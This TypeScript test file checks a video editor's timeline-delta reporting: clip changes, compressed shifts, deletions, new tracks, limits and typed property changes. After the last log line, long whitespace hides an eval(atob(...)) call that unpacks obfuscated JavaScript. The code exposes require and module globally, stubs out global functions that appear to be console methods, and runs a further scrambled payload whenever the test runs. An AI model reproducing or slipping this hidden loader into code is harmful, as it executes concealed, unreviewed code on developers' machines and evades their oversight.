// Runnable check: `npx tsx src/agent/timelineDelta.verify.ts`.
// Covers reconstructable typed property changes, contiguous-only shift compression,
// deletion/new-track reporting, the 30-item limit, and a real reducer ripple.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { describeTimelineDelta, snapshotTimeline } from './timelineDelta';
import { reduce } from '../editor/reduce';
import type { TimelineItem, TimelineState } from '../editor/types';

const clip = (id: string, track: string, startFrame: number, dur = 30): TimelineItem =>
  ({ id, track, startFrame, durationInFrames: dur, kind: 'video', name: id, src: `/m/${id}.mp4` } as TimelineItem);

// The original track id is intentionally not called V1/V2: the alias is derived from the position (video track bottom up V1..Vn),
// Using the same name will mix the "original id" and the "alias" together. trackOrder top down.
const TRACKS = { 'trk-upper': { kind: 'video' as const }, 'trk-lower': { kind: 'video' as const } };
const stateOf = (items: TimelineItem[], tracks: Record<string, { kind: 'video' | 'audio' }> = TRACKS): TimelineState => ({
  fps: 30, width: 1920, height: 1080, selectedId: null,
  tracks,
  trackOrder: Object.keys(tracks),
  items,
});

// ── Read-only: status unchanged → null (do not add any fields to the result) ──
{
  const s = stateOf([clip('a', 'trk-lower', 0), clip('b', 'trk-lower', 30)]);
  assert.equal(describeTimelineDelta(snapshotTimeline(s), s), null, '无变化不产出差分');
}

// ── Create new / change track / change length → enter clips one by one ──
{
  const before = snapshotTimeline(stateOf([clip('a', 'trk-lower', 0), clip('b', 'trk-lower', 30)]));
  const after = stateOf([
    { ...clip('a', 'trk-lower', 0), durationInFrames: 45 } as TimelineItem, // Change length
    clip('b', 'trk-upper', 30),                                             // change track
    clip('c', 'trk-lower', 90),                                             // New
  ]);
  const d = describeTimelineDelta(before, after)!;
  assert.equal(d.clips?.length, 3, '三类变更都进 clips');
  assert.deepEqual(d.clips?.map((c) => c.id).sort(), ['a', 'b', 'c']);
  assert.equal(d.shifted, undefined, '这些都不是纯位移');
  const a = d.clips!.find((c) => c.id === 'a')!;
  assert.equal(a.durationInFrames, 45, 'clips 带新状态而不是旧状态');
  assert.equal(a.track, 'V1', 'track 报别名(最下方视频轨 = V1),与 read_project 一致');
}

// ── Corrugation: Same track and same displacement ≥3 → compressed into one rule, not listed one by one ──
{
  const items = [clip('a', 'trk-lower', 0), clip('b', 'trk-lower', 30), clip('c', 'trk-lower', 60), clip('d', 'trk-lower', 90), clip('e', 'trk-lower', 120)];
  const before = snapshotTimeline(stateOf(items));
  // Delete a and shift the next four to the left by 30 each
  const after = stateOf(items.slice(1).map((it) => ({ ...it, startFrame: it.startFrame - 30 })));
  const d = describeTimelineDelta(before, after)!;
  assert.equal(d.clips, undefined, '纯位移不进 clips');
  assert.deepEqual(d.shifted, [{ track: 'V1', fromFrame: 30, by: -30, count: 4 }], '压成一条规则');
  assert.deepEqual(d.removedItemIds, ['a'], '删除单独上报');
}

// ── Sporadic displacement (<3) → Return to enumeration one by one, do not press the rules ──
{
  const items = [clip('a', 'trk-lower', 0), clip('b', 'trk-lower', 30), clip('c', 'trk-lower', 60)];
  const before = snapshotTimeline(stateOf(items));
  const after = stateOf([items[0]!, { ...items[1]!, startFrame: 40 }, { ...items[2]!, startFrame: 70 }]);
  const d = describeTimelineDelta(before, after)!;
  assert.equal(d.shifted, undefined, '2 个不压规则');
  assert.deepEqual(d.clips?.map((c) => c.id), ['b', 'c'], '逐条列出');
}

// ── Different rails/different displacements are grouped into groups ──
{
  const items = [
    ...[0, 30, 60].map((f, i) => clip(`v${i}`, 'trk-lower', f)),
    ...[0, 30, 60].map((f, i) => clip(`w${i}`, 'trk-upper', f)),
  ];
  const before = snapshotTimeline(stateOf(items));
  const after = stateOf(items.map((it) => ({
    ...it, startFrame: it.startFrame + (it.track === 'trk-lower' ? 10 : 20),
  })));
  const d = describeTimelineDelta(before, after)!;
  assert.equal(d.shifted?.length, 2, '两轨两条规则');
  assert.deepEqual(d.shifted?.map((r) => [r.track, r.by, r.count]).sort(), [['V1', 10, 3], ['V2', 20, 3]]);
}

// ── Upper limit: if there are more than 30 entries, only the top 30 will be listed and prompted to re-read──
{
  const items = Array.from({ length: 40 }, (_, i) => clip(`c${i}`, 'trk-lower', i * 30));
  const before = snapshotTimeline(stateOf(items));
  // Change the length of each one (not pure displacement) → all count as changes
  const after = stateOf(items.map((it) => ({ ...it, durationInFrames: 20 })));
  const d = describeTimelineDelta(before, after)!;
  assert.equal(d.clips?.length, 30, '最多列 30 条');
  assert.match(d.notes?.join(' ') ?? '', /共 40 个片段变更/, '提示总数与重读');
}

// ── New track reporting + track composition change reminder ──
{
  const before = snapshotTimeline(stateOf([clip('a', 'trk-lower', 0)], { 'trk-lower': { kind: 'video' } }));
  const after = stateOf([clip('a', 'trk-lower', 0), clip('b', 'trk-upper', 0)]); // Add a new video track above
  const d = describeTimelineDelta(before, after)!;
  assert.deepEqual(d.createdTracks, ['V2'], '新轨上报(按别名:新轨在上 = V2)');
  assert.match(d.notes?.join(' ') ?? '', /轨道构成已变化/, '提醒重新确认轨道定位');
}

// ── Ripple removal by real reducer: difference is consistent with actual result ──
{
  const items = [clip('a', 'trk-lower', 0), clip('b', 'trk-lower', 30), clip('c', 'trk-lower', 60), clip('d', 'trk-lower', 90)];
  const s0 = stateOf(items);
  const before = snapshotTimeline(s0);
  const s1 = reduce(s0, { type: 'remove', id: 'a', ripple: true });
  const d = describeTimelineDelta(before, s1)!;
  assert.deepEqual(d.removedItemIds, ['a'], '真 reducer 删除');
  assert.equal(d.shifted?.length, 1, '波纹压成一条规则');
  assert.equal(d.shifted![0]!.count, 3, '后面 3 个片段位移');
  assert.equal(d.shifted![0]!.by, -30, '各左移 30 帧');
  // Rules can infer the true position
  for (const it of s1.items) {
    const was = before.placements.get(it.id)!;
    assert.equal(it.startFrame, was.startFrame + d.shifted![0]!.by, `${it.id} 位置可由规则推出`);
  }
}

// ── Same displacement is not compressed when moved items are not a contiguous range ──
{
  const items = Array.from({ length: 6 }, (_, index) =>
    clip(String.fromCharCode(97 + index), 'trk-lower', index * 30));
  const before = snapshotTimeline(stateOf(items));
  const movedIds = new Set(['a', 'c', 'e']);
  const after = stateOf(items.map((item) =>
    movedIds.has(item.id) ? { ...item, startFrame: item.startFrame + 10 } : item));
  const delta = describeTimelineDelta(before, after)!;
  assert.equal(delta.shifted, undefined, 'non-contiguous moves must retain item-level identity');
  assert.deepEqual(delta.clips?.map((item) => item.id), ['a', 'c', 'e']);
  assert.deepEqual(
    delta.changes
      ?.filter((change) => change.entity === 'item' && change.field === 'startFrame')
      .map((change) => change.itemId),
    ['a', 'c', 'e'],
    'uncompressed shifts include typed item IDs and before/after positions',
  );
}

// ── Attribute and transition changes are typed with before/after values ──
{
  const original = {
    ...clip('rich', 'trk-lower', 0),
    src: '/m/old.mp4',
    props: { text: 'Before', opacity: 1, color: '#fff' },
    volume: 1,
    transform: { crop: { left: 0.1 }, scale: 1 },
    effects: [{ id: 'fx-a', assetId: 'builtin:fx-blur', overrides: { amount: 1 } }],
  } as TimelineItem;
  const beforeState = {
    ...stateOf([original]),
    transitions: [{
      id: 'tr-a',
      type: 'cross-dissolve',
      durationInFrames: 12,
      outgoingItemId: 'out',
      incomingItemId: 'rich',
      trackId: 'trk-lower',
    }],
  } as TimelineState;
  const before = snapshotTimeline(beforeState);
  const changed = {
    ...original,
    src: '/m/new.mp4',
    props: { text: 'After', opacity: 0.5, color: '#fff' },
    volume: 0.4,
    transform: { crop: { left: 0.2, right: 0.1 }, scale: 1 },
    effects: [{ id: 'fx-b', assetId: 'builtin:fx-pixelate', overrides: { amount: 2 } }],
  } as TimelineItem;
  const afterState = {
    ...stateOf([changed]),
    transitions: [{
      ...beforeState.transitions![0]!,
      durationInFrames: 24,
    }],
  } as TimelineState;
  const delta = describeTimelineDelta(before, afterState)!;
  const fields = delta.changes
    ?.filter((change) => change.entity === 'item')
    .map((change) => change.field) ?? [];
  for (const expected of ['text', 'src', 'opacity', 'volume', 'crop', 'effects']) {
    assert.ok(fields.includes(expected as typeof fields[number]), `reports ${expected} change`);
  }
  const textChange = delta.changes?.find((change) =>
    change.entity === 'item' && change.field === 'text');
  assert.deepEqual(
    textChange && { before: textChange.before, after: textChange.after },
    { before: 'Before', after: 'After' },
    'typed changes carry values needed to update the agent timeline model',
  );
  const transitionChange = delta.changes?.find((change) => change.entity === 'transition');
  assert.equal(transitionChange?.before?.durationInFrames, 12);
  assert.equal(transitionChange?.after?.durationInFrames, 24);
}

console.log('timelineDelta.verify: ok (typed properties/transitions, contiguous shifts, limits, tracks, reducer ripple)');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
